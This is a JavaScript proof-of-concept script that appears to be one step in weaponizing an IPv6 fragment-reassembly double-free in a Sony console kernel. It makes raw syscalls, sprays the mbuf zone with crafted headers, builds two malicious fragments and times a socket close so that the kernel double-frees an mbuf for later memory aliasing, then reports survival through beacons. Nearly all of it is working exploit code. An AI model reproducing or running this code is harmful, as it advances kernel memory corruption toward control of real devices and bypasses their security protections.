// ⚠ DESTRUCTIVE — NI1 weaponization step 1: can the double-free take the CLEAN m_freem fork and SURVIVE?
// Hypothesis: the L1=40 panic was rip6_input's sbappendaddr fork, because our proto-0 raw carrier matches
// the stale nxt=59 and gets the freed (M_PKTHDR-less) mbuf. If NO raw socket matches at free time,
// rip6_input instead does a plain m_freem -> the item is double-listed on the zone_mbuf bucket (the
// aliasing primitive) and the console survives.
// Test: fire the exact L1=40 trigger, then CLOSE the carrier immediately, then nanosleep + getpid.
//   - LIVE getpid=<nonzero> beacon  => SURVIVED: clean double-free took (deferred dispatch let the close
//                                      land before netisr) OR no-match path is benign -> proceed to aliasing.
//   - silence after stage          => panic: direct dispatch (carrier still matched at free) or the clean
//                                      double-free itself trips Sony UMA integrity -> that wall decides it.
// Beacons: NSV.

const NSV_L1 = 40;
const SYS_SOCKET = 0x61;
const SYS_SENDTO = 0x85;
const SYS_CLOSE = 0x6;
const SYS_NANOSLEEP = 0xf0;
const SYS_GETPID = 0x14;
const NSV_SOCK_RAW = 3;
const NSV_ICMPV6 = 58;
const NSV_DST = 60;
const NSV_FRAG = 44;
const NSV_SPRAY = 56;

function nsv_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function nsv_put(bytes) {
  const p = malloc(bytes.length);
  for (let i = 0; i < bytes.length; i++) write8(p + i, bytes[i]);
  return p;
}
function nsv_sin6() {
  const s = malloc(28);
  write8(s + 0, 28); write8(s + 1, AF_INET6); write8(s + 23, 1);
  return s;
}
function nsv_fragh(nxt, off8, more, id) {
  const ol = (off8 << 3) | (more ? 1 : 0);
  return [nxt, 0, (ol >> 8) & 0xff, ol & 0xff, (id >>> 24) & 0xff, (id >>> 16) & 0xff, (id >>> 8) & 0xff, id & 0xff];
}
function nsv_padn(n) { const o = [1, n - 2]; for (let i = 0; i < n - 2; i++) o.push(0); return o; }

let nsv = null;

function poc_run() {
  const sin6 = nsv_sin6();
  const calls = [];
  let slot = 1;
  const push = (c) => { calls.push(c); return slot++; };

  const raw = nsv_syscall(SYS_SOCKET, [AF_INET6, NSV_SOCK_RAW, 0]);
  raw.socket = true; push(raw);

  // spray zone_mbuf cache with {3b,00,00,00} (nxt=59 atomic) at the stale-read offset
  const body = [59, 0].concat(nsv_padn(6));
  while (body.length < 96) body.push(0x3b);
  body[92] = 0x3b; body[93] = 0x00; body[94] = 0x00; body[95] = 0x00;
  const sprayBuf = nsv_put(body);
  for (let i = 0; i < NSV_SPRAY; i++) {
    const s = nsv_syscall(SYS_SENDTO, [0, sprayBuf, body.length, 0, sin6, 28]); s.fd = true; push(s);
  }

  const L1 = NSV_L1;
  const hbh = [NSV_FRAG, 0].concat(nsv_padn(6));
  const id = 0x4e490000 | (L1 & 0xffff);
  const dst2 = [NSV_FRAG, (L1 >> 3) - 1].concat(nsv_padn(L1 - 2));
  const innerFrag = nsv_fragh(NSV_ICMPV6, 0, true, 0x7a7a0000 | L1);
  const echo = [128, 0, 0, 0, 0x33, 0x33, 0, 1].concat(new Array(24).fill(0x41));
  const f1 = nsv_put(hbh.concat(nsv_fragh(NSV_DST, 0, true, id), dst2));
  const f2 = nsv_put(hbh.concat(nsv_fragh(NSV_DST, L1 >> 3, false, id), innerFrag, echo));

  const s1 = nsv_syscall(SYS_SENDTO, [0, f1, 8 + 8 + dst2.length, 0, sin6, 28]); s1.fd = true;
  const s2 = nsv_syscall(SYS_SENDTO, [0, f2, 8 + 8 + innerFrag.length + echo.length, 0, sin6, 28]); s2.fd = true;
  const sl1 = push(s1); const sl2 = push(s2);

  // close the carrier before netisr runs the reassembly+free (removes the matching raw socket)
  const closec = nsv_syscall(SYS_CLOSE, [0]); closec.fd = true;
  const slc = push(closec);

  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 120000000);
  push(nsv_syscall(SYS_NANOSLEEP, [ts, 0]));
  const live = push(nsv_syscall(SYS_GETPID, []));

  nsv = { L1, sl1, sl2, slc, liveSlot: live };
  return calls;
}

function nsv_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!nsv) { beacon('NSV', 'state missing'); flush_beacons(); return; }
  beacon('NSV', `L1=${nsv.L1} f1=${nsv_res(nsv.sl1)} f2=${nsv_res(nsv.sl2)} close=${nsv_res(nsv.slc)} LIVE getpid=${nsv_res(nsv.liveSlot)} (nonzero => SURVIVED clean double-free path; silence => panic)`);
  flush_beacons();
}
